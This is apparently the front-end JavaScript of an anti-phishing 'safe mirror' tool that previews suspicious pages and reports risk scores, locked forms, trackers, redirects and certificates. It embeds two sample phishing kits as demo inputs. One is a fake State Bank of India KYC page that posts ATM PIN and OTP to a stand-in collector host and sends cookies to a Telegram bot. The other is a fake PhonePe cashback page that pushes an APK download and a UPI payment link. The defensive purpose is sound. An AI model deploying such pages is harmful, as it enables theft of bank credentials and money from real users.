/* Satark Zero-Risk Safe Mirror App */

let lang = "en";
let mirrorMode = "live";
let lastMirrorData = null;

const CAPTURED_KITS = {
  kit_telegram: {
    url: "http://sbi-yono-kyc-update.xyz/verify",
    html: `<!DOCTYPE html><html><head><title>State Bank of India - OnlineSBI KYC Verification</title></head>
<body>
  <h1>OnlineSBI Account Reactivation</h1>
  <p>Your YONO account is temporarily suspended. Enter ATM PIN & OTP immediately to prevent block.</p>
  <form action="https://evil-collector-node.xyz/steal.php" method="POST">
    <input type="text" name="cif" placeholder="CIF / Account Number"/>
    <input type="password" name="atm_pin" placeholder="ATM PIN"/>
    <input type="text" name="otp" placeholder="6-Digit OTP"/>
    <button type="submit">Verify KYC</button>
  </form>
  <img src="https://tracker.evil.xyz/pixel.gif" width="1" height="1"/>
  <script>
    fetch("https://api.telegram.org/bot71928371:AAFakeDemoBotToken/sendMessage?chat_id=99182&text=" + document.cookie);
  </script>
</body></html>`,
  },
  kit_apk: {
    url: "https://phonepe-cashback-claim.web.app/reward",
    html: `<!DOCTYPE html><html><head><title>PhonePe Rs 5,000 Diwali Cashback</title></head>
<body>
  <h1>Congratulations! Claim Your Rs 5,000 Reward</h1>
  <p>Tap below to receive instant cashback or download the verification app.</p>
  <a href="upi://pay?pa=cashback.reward@okaxis&pn=PhonePe%20Cashback&am=5000&tn=Claim">Tap to Receive Rs 5,000</a>
  <a href="https://cdn-drop.top/files/PhonePe_Cashback_Verify.apk">Download Verify App (.apk)</a>
  <script>
    window.location.href = "https://cdn-drop.top/files/PhonePe_Cashback_Verify.apk";
  </script>
</body></html>`,
  },
};

function esc(s) {
  return String(s || "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

function scrollToSection(id) {
  const el = document.getElementById(id);
  if (el) el.scrollIntoView({ behavior: "smooth", block: "start" });
}
window.scrollToSection = scrollToSection;

// ── NAVBAR & BIDIRECTIONAL SCROLL ─────────────────────────
let lastScrollY = window.scrollY;
window.addEventListener(
  "scroll",
  () => {
    const curY = window.scrollY;
    const scrollingUp = curY < lastScrollY;
    lastScrollY = curY;
    document.body.classList.toggle("scrolling-up", scrollingUp && curY > 30);
    document.getElementById("navbar").classList.toggle("scrolled", curY > 20);
    const docH = Math.max(1, document.documentElement.scrollHeight - window.innerHeight);
    const prog = document.getElementById("scrollProgress");
    if (prog) prog.style.width = `${Math.min(100, Math.max(0, (curY / docH) * 100))}%`;
    const topBtn = document.getElementById("scrollTopBtn");
    if (topBtn) topBtn.classList.toggle("show", curY > 220);
  },
  { passive: true }
);

document.getElementById("scrollTopBtn")?.addEventListener("click", () => {
  window.scrollTo({ top: 0, behavior: "smooth" });
});

function openNav() {
  document.getElementById("navOverlay").classList.add("open");
  document.getElementById("hamburgerBtn").classList.add("open");
  document.body.style.overflow = "hidden";
}
function closeNav() {
  document.getElementById("navOverlay").classList.remove("open");
  document.getElementById("hamburgerBtn").classList.remove("open");
  document.body.style.overflow = "";
}
document.getElementById("hamburgerBtn").addEventListener("click", () => {
  document.getElementById("navOverlay").classList.contains("open") ? closeNav() : openNav();
});
document.getElementById("navBackdrop").addEventListener("click", closeNav);
document.querySelectorAll(".nav-link[data-scroll]").forEach((btn) => {
  btn.addEventListener("click", () => {
    closeNav();
    scrollToSection(btn.getAttribute("data-scroll"));
  });
});

let revealObs = null;
function initReveal() {
  if (revealObs) revealObs.disconnect();
  revealObs = new IntersectionObserver(
    (entries) => {
      entries.forEach((e) => {
        if (e.isIntersecting) e.target.classList.add("visible");
        else e.target.classList.remove("visible");
      });
    },
    { threshold: 0.1 }
  );
  document.querySelectorAll(".reveal").forEach((el) => revealObs.observe(el));
}

function setMirrorMode(mode) {
  mirrorMode = mode;
  document.querySelectorAll("#mirrorModeDock .mode-pill").forEach((p) => {
    p.classList.toggle("active", p.getAttribute("data-mmode") === mode);
  });
  document.getElementById("htmlSourceWrap").classList.toggle("hidden", mode !== "html");
}

document.querySelectorAll("#mirrorModeDock .mode-pill").forEach((p) => {
  p.addEventListener("click", () => setMirrorMode(p.getAttribute("data-mmode")));
});

function renderMirrorResult(d) {
  lastMirrorData = d;
  const pill = document.getElementById("mirrorVerdictPill");
  const colorMap = { Safe: "#34d399", Suspicious: "#fbbf24", Dangerous: "#f87171" };
  const col = colorMap[d.risk_level] || "#60a5fa";
  pill.style.borderColor = col;
  pill.style.color = col;
  pill.textContent = `${d.risk_labels?.[lang] || d.risk_level} · ${d.risk_score}/100`;

  const stats = d.sandbox_stats || {};
  const preview = d.stripped_preview || {};
  const formsHtml = (preview.forms || []).length
    ? preview.forms
        .map(
          (f) => `
        <div class="wire-form-box">
          <div style="font-size:0.76rem;color:#fca5a5;font-weight:700;">
            Blocked Form (${esc(f.method)}) submitting to <code>${esc(f.action)}</code>
          </div>
          <div>
            ${(f.fields || [])
              .map((fld) => `<span class="wire-field-pill">${esc(fld.placeholder || fld.name || fld.type)}</span>`)
              .join("")}
          </div>
        </div>`
        )
        .join("")
    : "";

  const linksHtml = (preview.links || []).length
    ? preview.links
        .slice(0, 4)
        .map((l) => `<div class="wire-line">Link: <strong>${esc(l.text)}</strong> &rarr; <span style="color:var(--t3);">${esc(l.href)}</span></div>`)
        .join("")
    : "";

  const sinksHtml =
    (d.exfiltration_sinks || []).length || (d.hidden_traps || []).length
      ? `
      <div class="wire-section-label" style="color:#fca5a5;">Hidden Traps &amp; Data Collectors Found</div>
      ${(d.exfiltration_sinks || [])
        .map((s) => `<div class="sink-card"><strong>${esc(s.type)}:</strong> <code>${esc(s.target)}</code></div>`)
        .join("")}
      ${(d.hidden_traps || [])
        .map((t) => `<div class="sink-card"><strong>Blocked Action:</strong> ${esc(t)}</div>`)
        .join("")}
    `
      : "";

  const hopsHtml = (d.redirect_chain || [])
    .map(
      (h) => `
      <div class="hop-item">
        <span class="hop-badge">Step ${h.hop} (${esc(h.status)})</span>
        <span style="color:var(--t2);word-break:break-all;">${esc(h.url)}</span>
      </div>`
    )
    .join("");

  const tls = d.tls_info || {};
  const tlsHtml = tls.available
    ? tls.verified
      ? `Valid HTTPS certificate — Issued by <strong>${esc(tls.issuer)}</strong> for <code>${esc(tls.subject)}</code> (Expires: ${esc(tls.valid_until)})`
      : `Certificate warning: ${esc(tls.error || "Invalid certificate")}`
    : `${esc(tls.reason || "No HTTPS certificate info")}`;

  const reasonsHtml = (d.reasons || [])
    .map((r) => `<div class="wire-line">• ${esc(r[lang] || r.en || "")}</div>`)
    .join("");

  document.getElementById("mirrorOutput").innerHTML = `
    <div class="telemetry-grid">
      <div class="tel-box"><strong>${stats.scripts_neutralized || 0}</strong><span>Scripts Blocked</span></div>
      <div class="tel-box"><strong>${stats.forms_locked || 0}</strong><span>Forms Locked</span></div>
      <div class="tel-box"><strong>${stats.trackers_blocked || 0}</strong><span>Trackers Stripped</span></div>
      <div class="tel-box"><strong style="color:${col};">${d.risk_score}/100</strong><span>Risk Score</span></div>
    </div>

    ${sinksHtml}

    <div class="wire-section-label">Safe Text Preview (Page Never Opened in Browser)</div>
    <div class="wireframe-screen">
      <div class="wire-bar">
        <span>Safe preview (scripts &amp; downloads blocked)</span>
        <span>${esc(d.mode === "html_source" ? "HTML Source" : "Live Fetch")}</span>
      </div>
      <div class="wire-body">
        <div class="wire-title">${esc(preview.title)}</div>
        <div class="wire-url">Final Destination: ${esc(d.final_url)}</div>
        ${d.fetch_error ? `<div class="sink-card" style="background:rgba(245,158,11,0.08);border-color:rgba(245,158,11,0.35);color:#fde68a;">Probe Note: ${esc(d.fetch_error)}</div>` : ""}
        ${(preview.headings || []).map((h) => `<div class="wire-line" style="font-weight:700;color:var(--t1);">${esc(h)}</div>`).join("")}
        ${formsHtml}
        ${(preview.text_lines || []).slice(0, 5).map((t) => `<div class="wire-line">${esc(t)}</div>`).join("")}
        ${linksHtml}
      </div>
    </div>

    <div class="wire-section-label">🔀 Redirect Chain (${(d.redirect_chain || []).length} Hop)</div>
    ${hopsHtml}

    <div class="wire-section-label">🔐 TLS / SSL Certificate X-Ray</div>
    <div class="tls-box">${tlsHtml}</div>

    <div class="wire-section-label">📋 Security Findings</div>
    ${reasonsHtml}
  `;
}

async function runSafeMirror() {
  const url = document.getElementById("mirrorUrlInput").value.trim();
  const html_override = mirrorMode === "html" ? document.getElementById("mirrorHtmlInput").value.trim() : null;
  if (!url) return;

  const btn = document.getElementById("runMirrorBtn");
  btn.disabled = true;
  btn.textContent = lang === "hi" ? "सैंडबॉक्स जांच जारी..." : "Probing in Sandbox...";

  try {
    const res = await fetch("/api/mirror/inspect", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ url, html_override }),
    });
    if (!res.ok) throw new Error("Mirror failed");
    const data = await res.json();
    renderMirrorResult(data);
  } catch (_) {
    alert("Could not reach Satark server.");
  } finally {
    btn.disabled = false;
    btn.textContent = lang === "hi" ? "🔮 सुरक्षित मिरर में खोलें →" : "🔮 Open in Safe Mirror →";
  }
}

document.getElementById("runMirrorBtn").addEventListener("click", runSafeMirror);

document.querySelectorAll("[data-mpreset]").forEach((btn) => {
  btn.addEventListener("click", () => {
    const key = btn.getAttribute("data-mpreset");
    if (key === "live_seo") {
      setMirrorMode("live");
      document.getElementById("mirrorUrlInput").value = "https://chrisleverseo.com/tools/random-url-generator/";
      document.getElementById("mirrorHtmlInput").value = "";
    } else if (key === "live_python") {
      setMirrorMode("live");
      document.getElementById("mirrorUrlInput").value = "https://docs.python.org/3/";
      document.getElementById("mirrorHtmlInput").value = "";
    } else if (CAPTURED_KITS[key]) {
      setMirrorMode("html");
      document.getElementById("mirrorUrlInput").value = CAPTURED_KITS[key].url;
      document.getElementById("mirrorHtmlInput").value = CAPTURED_KITS[key].html;
    }
    runSafeMirror();
  });
});

document.getElementById("langBtn").addEventListener("click", () => {
  lang = lang === "en" ? "hi" : "en";
  document.getElementById("langBtn").textContent = lang === "en" ? "हिंदी में देखें" : "Switch to English";
  document.getElementById("runMirrorBtn").textContent =
    lang === "hi" ? "🔮 सुरक्षित मिरर में खोलें →" : "🔮 Open in Safe Mirror →";
  if (lastMirrorData) renderMirrorResult(lastMirrorData);
});

initReveal();
